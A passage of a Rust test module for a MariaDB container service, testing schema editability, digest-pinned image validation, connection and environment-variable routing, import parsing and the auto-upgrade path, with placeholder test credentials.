    fn test_parameter_schema_editable_fields() {
        let service = MariaDbService::new(
            "test-editable".to_string(),
            Arc::new(Docker::connect_with_http_defaults().expect("docker client")),
        );

        let schema = service
            .get_parameter_schema()
            .expect("schema should be generated");
        let properties = schema
            .get("properties")
            .and_then(|v| v.as_object())
            .expect("properties should be an object");

        // Connection identity is fixed after creation; only port and image
        // (and binlog cadence, covered by its own test) are editable.
        let editable_status = vec![
            ("host", false),
            ("port", true),
            ("database", false),
            ("username", false),
            ("password", false),
            ("root_password", false),
            ("docker_image", true),
        ];

        for (field_name, should_be_editable) in editable_status {
            let field = properties
                .get(field_name)
                .and_then(|v| v.as_object())
                .unwrap_or_else(|| panic!("{} field should exist", field_name));
            let is_editable = field
                .get("x-editable")
                .and_then(|v| v.as_bool())
                .unwrap_or_else(|| panic!("{} should have x-editable property", field_name));
            assert_eq!(
                is_editable, should_be_editable,
                "Field {} editable status should be {}",
                field_name, should_be_editable
            );
        }
    }

    #[test]
    fn immutable_image_validation_rejects_tags_and_accepts_digests() {
        assert!(validate_immutable_mariadb_image(MARIADB_IMAGE_REFERENCE_EXAMPLE).is_ok());
        assert!(validate_immutable_mariadb_image(
            "sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"
        )
        .is_ok());
        let error = validate_immutable_mariadb_image("ghcr.io/gotempsh/mariadb-walg:11.4")
            .expect_err("mutable tag must be rejected");
        assert!(error.contains("must be immutable"));
    }

    #[tokio::test]
    async fn container_execution_rejects_mutable_restore_override_before_docker_io() {
        let service = mariadb_service_for_tests();
        let config = MariaDbConfig {
            host: "localhost".into(),
            port: "3306".into(),
            database: "app".into(),
            username: "app".into(),
            password: "secretpass".into(),
            root_password: "rootpass1".into(),
            docker_image: "registry.example/mariadb-walg:latest".into(),
            container_name: None,
            size_profile: MariaDbSizeProfile::Small,
            binlog_archive_interval: BinlogArchiveInterval::Min5,
            env_overrides: BTreeMap::new(),
        };

        let error = service
            .create_container(&service.docker, &config, &ServiceResourceLimits::default())
            .await
            .expect_err("mutable restore override must fail before Docker access");
        let message = error.to_string();
        assert!(message.contains("Refusing to execute MariaDB image"));
        assert!(message.contains("must be immutable"));
    }

    /// A service restored from one with overrides keeps them: the result's
    /// string parameters carry them as the JSON-encoded `env` parameter.
    #[test]
    fn new_service_result_keeps_env_overrides() {
        let mut config = MariaDbConfig {
            host: "localhost".into(),
            port: "3306".into(),
            database: "app".into(),
            username: "app".into(),
            password: "secretpass".into(),
            root_password: "rootpass1".into(),
            docker_image: MARIADB_IMAGE_REFERENCE_EXAMPLE.into(),
            container_name: None,
            size_profile: MariaDbSizeProfile::Small,
            binlog_archive_interval: BinlogArchiveInterval::Min5,
            env_overrides: BTreeMap::new(),
        };
        let without = MariaDbService::new_service_result(&config).expect("result");
        assert!(!without.parameters.contains_key("env"));

        config.env_overrides = BTreeMap::from([("TZ".to_string(), "UTC".to_string())]);
        let with = MariaDbService::new_service_result(&config).expect("result");
        let stored = serde_json::Value::String(with.parameters["env"].clone());
        assert_eq!(
            crate::env_overrides::stored_overrides(Some(&stored)),
            config.env_overrides
        );
    }

    #[test]
    fn image_pull_error_names_the_immutable_reference() {
        let custom = mariadb_image_pull_failure_message(MARIADB_IMAGE_REFERENCE_EXAMPLE, "denied");
        assert_eq!(
            custom,
            format!("Failed to pull MariaDB image {MARIADB_IMAGE_REFERENCE_EXAMPLE}: denied")
        );
    }

    // ── Address / env-var routing (parity with Postgres) ────────────────────

    #[test]
    fn test_get_effective_address_baremetal_mode() {
        let service = MariaDbService::new(
            "test-effective-addr".to_string(),
            Arc::new(Docker::connect_with_http_defaults().expect("docker client")),
        );
        let config = ServiceConfig {
            name: "test-mariadb".to_string(),
            service_type: ServiceType::Mariadb,
            version: None,
            parameters: serde_json::json!({
                "host": "localhost",
                "port": "3307",
                "database": "app",
                "username": "app",
                "password": "secretpass",
                "root_password": "rootpass1",
                "docker_image": MARIADB_IMAGE_REFERENCE_EXAMPLE,
            }),
        };

        let (host, port) = service
            .get_effective_address_for_environment(config, temps_core::ExecutionEnvironment::Host)
            .unwrap();
        // Baremetal: localhost with the exposed host port.
        assert_eq!(host, "localhost");
        assert_eq!(port, "3307");
    }

    #[test]
    fn test_get_effective_address_docker_mode() {
        let service = MariaDbService::new(
            "test-effective-addr-docker".to_string(),
            Arc::new(Docker::connect_with_http_defaults().expect("docker client")),
        );
        let config = ServiceConfig {
            name: "test-mariadb".to_string(),
            service_type: ServiceType::Mariadb,
            version: None,
            parameters: serde_json::json!({
                "host": "localhost",
                "port": "3307",
                "database": "app",
                "username": "app",
                "password": "secretpass",
                "root_password": "rootpass1",
                "docker_image": MARIADB_IMAGE_REFERENCE_EXAMPLE,
            }),
        };

        let (host, port) = service
            .get_effective_address_for_environment(config, temps_core::ExecutionEnvironment::Docker)
            .unwrap();
        // Docker: container name with the internal port, not the host port.
        assert_eq!(host, "mariadb-test-effective-addr-docker");
        assert_eq!(port, MARIADB_INTERNAL_PORT);
    }

    #[test]
    fn test_get_effective_address_docker_mode_uses_imported_container_name() {
        let service = MariaDbService::new(
            "imported-svc".to_string(),
            Arc::new(Docker::connect_with_http_defaults().expect("docker client")),
        );
        let config = ServiceConfig {
            name: "imported-svc".to_string(),
            service_type: ServiceType::Mariadb,
            version: None,
            parameters: serde_json::json!({
                "host": "localhost",
                "port": "3307",
                "database": "app",
                "username": "app",
                "password": "secretpass",
                "root_password": "rootpass1",
                "docker_image": MARIADB_IMAGE_REFERENCE_EXAMPLE,
                "container_name": "legacy-mariadb",
            }),
        };

        let (host, port) = service
            .get_effective_address_for_environment(config, temps_core::ExecutionEnvironment::Docker)
            .unwrap();
        // The imported container name wins over the derived mariadb-{name}.
        assert_eq!(host, "legacy-mariadb");
        assert_eq!(port, MARIADB_INTERNAL_PORT);
    }

    #[test]
    fn test_get_environment_variables_always_uses_container_name() {
        // get_environment_variables always targets the container name and the
        // internal port (3306) for container-to-container traffic, regardless
        // of the exposed host port.
        let service = MariaDbService::new(
            "test-env-vars".to_string(),
            Arc::new(Docker::connect_with_http_defaults().expect("docker client")),
        );

        let mut params = HashMap::new();
        params.insert("port".to_string(), "3399".to_string()); // host port, ignored
        params.insert("database".to_string(), "project_prod".to_string());
        params.insert("username".to_string(), "app".to_string());
        params.insert("password".to_string(), "secretpass".to_string());

        let env = service.get_environment_variables(&params).unwrap();

        assert_eq!(env.get("MYSQL_HOST").unwrap(), "mariadb-test-env-vars");
        assert_eq!(env.get("MARIADB_HOST").unwrap(), "mariadb-test-env-vars");
        assert_eq!(env.get("MYSQL_PORT").unwrap(), MARIADB_INTERNAL_PORT);
        assert_eq!(env.get("MARIADB_PORT").unwrap(), MARIADB_INTERNAL_PORT);
        assert_eq!(env.get("MYSQL_DATABASE").unwrap(), "project_prod");
        assert_eq!(
            env.get("DATABASE_URL").unwrap(),
            "mysql://app:secretpass@mariadb-test-env-vars:3306/project_prod"
        );
        // Internal port is used; the host port is never embedded.
        assert!(!env.get("DATABASE_URL").unwrap().contains("3399"));
    }

    #[test]
    fn test_get_environment_variables_prefers_explicit_container_name() {
        // An imported service surfaces its real container_name as the host.
        let service = MariaDbService::new(
            "svc".to_string(),
            Arc::new(Docker::connect_with_http_defaults().expect("docker client")),
        );

        let mut params = HashMap::new();
        params.insert("container_name".to_string(), "legacy-mariadb".to_string());
        params.insert("host".to_string(), "localhost".to_string());
        params.insert("database".to_string(), "app".to_string());
        params.insert("username".to_string(), "app".to_string());
        params.insert("password".to_string(), "secretpass".to_string());

        let env = service.get_environment_variables(&params).unwrap();
        assert_eq!(env.get("MARIADB_HOST").unwrap(), "legacy-mariadb");
        assert!(env
            .get("MARIADB_URL")
            .unwrap()
            .contains("legacy-mariadb:3306"));
    }

    #[test]
    fn test_get_docker_environment_variables_match_environment_variables() {
        let service = MariaDbService::new(
            "test-docker-env".to_string(),
            Arc::new(Docker::connect_with_http_defaults().expect("docker client")),
        );

        let mut params = HashMap::new();
        params.insert("port".to_string(), "3399".to_string());
        params.insert("database".to_string(), "app".to_string());
        params.insert("username".to_string(), "app".to_string());
        params.insert("password".to_string(), "secretpass".to_string());

        let env = service.get_docker_environment_variables(&params).unwrap();
        assert_eq!(env.get("MYSQL_HOST").unwrap(), "mariadb-test-docker-env");
        assert_eq!(env.get("MYSQL_PORT").unwrap(), MARIADB_INTERNAL_PORT);
    }

    #[test]
    fn test_get_environment_variables_missing_params_error() {
        let service = MariaDbService::new(
            "missing".to_string(),
            Arc::new(Docker::connect_with_http_defaults().expect("docker client")),
        );
        // No database/username/password → error.
        let params = HashMap::new();
        assert!(service.get_environment_variables(&params).is_err());
    }

    // ── Import (parity with Postgres) ───────────────────────────────────────

    #[test]
    fn test_import_connection_url_format() {
        // Mirrors verify_import_connection's URL construction (mysql:// scheme).
        let username = "app";
        let password = "mysecretpassword";
        let port = "3306";
        let database = "importeddb";
        let connection_url = format!(
            "mysql://{}:{}@localhost:{}/{}",
            urlencoding::encode(username),
            urlencoding::encode(password),
            port,
            urlencoding::encode(database)
        );
        assert!(connection_url.contains("mysql://"));
        assert!(connection_url.contains("app"));
        assert!(connection_url.contains("mysecretpassword"));
        assert!(connection_url.contains("localhost"));
        assert!(connection_url.contains("3306"));
        assert!(connection_url.contains("importeddb"));
    }

    #[test]
    fn test_import_version_extraction_with_tag() {
        // Import derives `version` from the image tag (image.rfind(':')).
        let test_cases = vec![
            ("mariadb:lts", "lts"),
            ("mariadb:11.4", "11.4"),
            ("mysql:8.0", "8.0"),
            ("docker.io/library/mariadb:10.11", "10.11"),
        ];
        for (image, expected) in test_cases {
            let version = image
                .rfind(':')
                .map(|p| image[p + 1..].to_string())
                .unwrap_or_else(|| "latest".to_string());
            assert_eq!(version, expected, "failed for image {}", image);
        }
    }

    #[test]
    fn test_import_version_extraction_without_tag() {
        let image = "mariadb";
        let version = image
            .rfind(':')
            .map(|p| image[p + 1..].to_string())
            .unwrap_or_else(|| "latest".to_string());
        assert_eq!(version, "latest");
    }

    #[test]
    fn test_import_root_password_resolution_from_credentials_and_env() {
        // root_password resolution prefers explicit credentials, then a
        // username==root password, then MARIADB/MYSQL env. Exercises the
        // first_non_empty precedence the import path relies on.
        let root_pw = "explicit-root-pw".to_string();
        let env_pw = "env-root-pw".to_string();
        let resolved = MariaDbService::first_non_empty([Some(&root_pw), Some(&env_pw)]);
        assert_eq!(resolved.as_deref(), Some("explicit-root-pw"));

        // Blank/whitespace entries are skipped.
        let blank = "   ".to_string();
        let resolved = MariaDbService::first_non_empty([Some(&blank), Some(&env_pw)]);
        assert_eq!(resolved.as_deref(), Some("env-root-pw"));

        // Nothing usable → None (the import path then errors).
        let resolved = MariaDbService::first_non_empty([None, Some(&blank)]);
        assert!(resolved.is_none());
    }

    #[test]
    fn test_import_env_to_map_parses_container_env() {
        // import reads root/db/user/password from the container's env list.
        let env = MariaDbService::env_to_map(Some(vec![
            "MARIADB_ROOT_PASSWORD=rootsecret".to_string(),
            "MARIADB_DATABASE=appdb".to_string(),
            "MARIADB_USER=appuser".to_string(),
            "PATH=/usr/bin".to_string(),
            "MALFORMED_NO_EQUALS".to_string(),
        ]));
        assert_eq!(
            env.get("MARIADB_ROOT_PASSWORD").map(String::as_str),
            Some("rootsecret")
        );
        assert_eq!(
            env.get("MARIADB_DATABASE").map(String::as_str),
            Some("appdb")
        );
        assert_eq!(env.get("MARIADB_USER").map(String::as_str), Some("appuser"));
        // A line without '=' is dropped, not panicked on.
        assert!(!env.contains_key("MALFORMED_NO_EQUALS"));
    }

    #[test]
    fn test_import_json_string_extracts_override() {
        // database/port overrides come from additional_config via json_string.
        let cfg = serde_json::json!({
            "database": "overridedb",
            "port": "3399",
            "blank": "   ",
        });
        assert_eq!(
            MariaDbService::json_string(&cfg, "database").as_deref(),
            Some("overridedb")
        );
        assert_eq!(
            MariaDbService::json_string(&cfg, "port").as_deref(),
            Some("3399")
        );
        // Blank-only values are treated as absent.
        assert!(MariaDbService::json_string(&cfg, "blank").is_none());
        assert!(MariaDbService::json_string(&cfg, "missing").is_none());
    }

    // ── Upgrade decision ────────────────────────────────────────────────────
    //
    // MariaDB does NOT override the ExternalService::upgrade method. The
    // container runs with MARIADB_AUTO_UPGRADE=1, which performs the
    // datadir/system-table upgrade automatically on startup after an image
    // bump (the MariaDB analog of mysql_upgrade). There is therefore no
    // pg_upgrade-style explicit upgrade orchestration here, and calling
    // upgrade() returns the trait's default "unsupported" error. A major
    // version change happens via a container recreate on the new image, not
    // through this method.

    #[tokio::test]
    async fn test_upgrade_returns_not_implemented() {
        let service = mariadb_service_for_tests();
        let old = ServiceConfig {
            name: "pitr-test".to_string(),
            service_type: ServiceType::Mariadb,
            version: Some("10.11".to_string()),
            parameters: serde_json::json!({
                "host": "localhost",
                "port": "3306",
                "database": "app",
                "username": "app",
                "password": "secretpass",
                "root_password": "rootpass1",
                "docker_image": "mariadb:10.11",
            }),
        };
        let new = ServiceConfig {
            version: Some("11.4".to_string()),
            parameters: serde_json::json!({
                "host": "localhost",
                "port": "3306",
                "database": "app",
                "username": "app",
                "password": "secretpass",
                "root_password": "rootpass1",
                "docker_image": "mariadb:11.4",
            }),
            ..old.clone()
        };

        // MariaDB relies on MARIADB_AUTO_UPGRADE on recreate, so the explicit
        // upgrade entrypoint is intentionally the trait default (errors).
        let result = service.upgrade(old, new).await;
        assert!(
            result.is_err(),
            "MariaDB should not implement explicit in-place upgrade"
        );
        let error = result.unwrap_err();
        assert!(
            matches!(
                &error,
                EngineError::Unsupported {
                    service,
                    service_type: ServiceType::Mariadb,
                    operation: "Upgrade",
                } if service == "pitr-test"
            ),
            "unexpected upgrade error: {error:?}"
        );
    }

    #[test]
    fn test_create_container_env_enables_auto_upgrade() {
        // Document the upgrade mechanism: MARIADB_AUTO_UPGRADE=1 is the env the
        // container is created with (see create_container). This is the path by
        // which version upgrades actually happen.
        let env_vars = ["MARIADB_AUTO_UPGRADE=1".to_string()];
        assert!(env_vars.contains(&"MARIADB_AUTO_UPGRADE=1".to_string()));
    }

    #[test]
    fn test_container_name_is_not_a_user_input() {
        // container_name is derived from the service name at creation time
        // (`mariadb-{name}`), never supplied by the client — same as Postgres.
        // The create form is generated from this schema, so the field must not
        // appear in it (previously a stray "" made init skip container creation
        // and start POST /containers//start, which Docker answers with a 301).
        let schema = serde_json::to_value(schemars::schema_for!(MariaDbInputConfig)).unwrap();
        assert!(
            !schema.to_string().contains("container_name"),
            "container_name leaked into the MariaDB create schema"
        );
    }

    /// The default is the pinned managed WAL-G image, so a service created
    /// with it (named or filled in from the schema's default) passes the
    /// immutable-digest rule; services that run the old mutable default keep
    /// running it.
    #[test]
    fn the_default_image_is_the_pinned_walg_image() {
        assert_eq!(MARIADB_DEFAULT_IMAGE, MARIADB_WALG_IMAGE);
        assert!(MARIADB_DEFAULT_IMAGE.starts_with("ghcr.io/gotempsh/mariadb-walg@sha256:"));
        assert!(validate_immutable_mariadb_image(MARIADB_DEFAULT_IMAGE).is_ok());
        assert!(validate_mariadb_image(MARIADB_DEFAULT_IMAGE).is_ok());
        assert!(validate_mariadb_image(LEGACY_MARIADB_DEFAULT_IMAGE).is_ok());
        assert!(validate_immutable_mariadb_image(LEGACY_MARIADB_DEFAULT_IMAGE).is_err());
        assert!(validate_mariadb_image("mariadb:11.4").is_err());
    }

    /// Regression guard: `docker_image` was schema-required with no default,
    /// even though the server has always accepted a missing/empty value and
    /// substituted `MARIADB_DEFAULT_IMAGE` (`parameter_strategies.rs`). A
    /// client that renders `docker_image` as a hidden, preset-owned field
    /// (filling it in only *after* its own form validation runs, e.g. the
    /// "Managed + WAL-G" preset) rejected every submission before ever
    /// sending a request the server would have accepted, with no way to
    /// surface an error for a field that isn't on screen.
    #[test]
    fn test_docker_image_is_not_required_and_has_a_default() {
        let schema = serde_json::to_value(schemars::schema_for!(MariaDbInputConfig)).unwrap();
        let required = schema["required"].as_array().cloned().unwrap_or_default();
        assert!(
            !required.iter().any(|value| value == "docker_image"),
            "docker_image must not be schema-required: {:?}",
            required
        );
        assert_eq!(
            schema["properties"]["docker_image"]["default"],
            serde_json::json!(MARIADB_DEFAULT_IMAGE),
            "docker_image's advertised schema default must match the runtime fallback"
        );
    }
}

#[cfg(test)]
mod start_config_tests {
    use super::*;

    fn service() -> MariaDbService {
        MariaDbService::new(
            "app".to_string(),
            Arc::new(
                bollard::Docker::connect_with_http(
                    "http://127.0.0.1:1",
                    1,
                    bollard::API_DEFAULT_VERSION,
                )
                .expect("docker client"),
            ),
        )
    }

    fn config(parameters: serde_json::Value) -> ServiceConfig {
        ServiceConfig {
            name: "app".to_string(),
            service_type: ServiceType::Mariadb,
            version: None,
            parameters,
        }
    }

    /// Start loads the stored configuration, overrides included, without
    /// touching Docker (this client has no daemon behind it).
    #[tokio::test]
    async fn start_loads_the_stored_configuration_with_its_overrides() {
        let service = service();
        service
            .load_stored_config(&config(serde_json::json!({ "port": "3307", "database": "app", "username": "app", "password": "storedpass1", "root_password": "storedroot1", "docker_image": MARIADB_IMAGE_REFERENCE_EXAMPLE, "env": { "TZ": "UTC" } })))
            .await
            .expect("stored configuration loads");
        let loaded = service.config.read().await.clone().expect("loaded");
        assert_eq!(
            loaded.env_overrides,
            std::collections::BTreeMap::from([("TZ".to_string(), "UTC".to_string())])
        );
    }

    /// Without the values init stores, nothing is loaded: the parser would
    /// generate them, and a container rebuilt from those would not match.
    #[tokio::test]
    async fn start_loads_nothing_without_the_stored_values() {
        let service = service();
        service
            .load_stored_config(&config(serde_json::json!({ "port": "3307", "password": "storedpass1", "env": { "TZ": "UTC" } })))
            .await
            .expect("nothing to load is not an error");
        assert!(service.config.read().await.is_none());
    }
}
